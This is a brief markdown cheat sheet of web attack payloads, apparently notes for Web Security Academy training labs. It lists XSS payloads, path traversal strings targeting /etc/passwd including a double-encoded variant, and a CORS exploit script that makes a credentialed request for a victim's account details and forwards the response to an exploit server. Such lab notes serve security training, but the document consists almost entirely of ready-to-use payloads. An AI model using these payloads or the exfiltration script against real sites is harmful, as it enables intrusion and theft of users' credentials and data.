## XSS
`'-alert(1)-'` <br>
`<img src=1 onerror=alert(1)>`

## File Traversal
`../../../etc/passwd` <br>
`..%252f..%252f..%252fetc/passwd`

## CORS
**Exploit Server**
```js
<script>
        const request = new XMLHttpRequest();
        request.open('GET', 'https://LAB-ID.web-security-academy.net/accountDetails', true);

        request.onload = function() {
           window.location.href = '/myKey?key=' + request.responseText;
        };

        request.withCredentials = true;
        request.send();
</script>
```
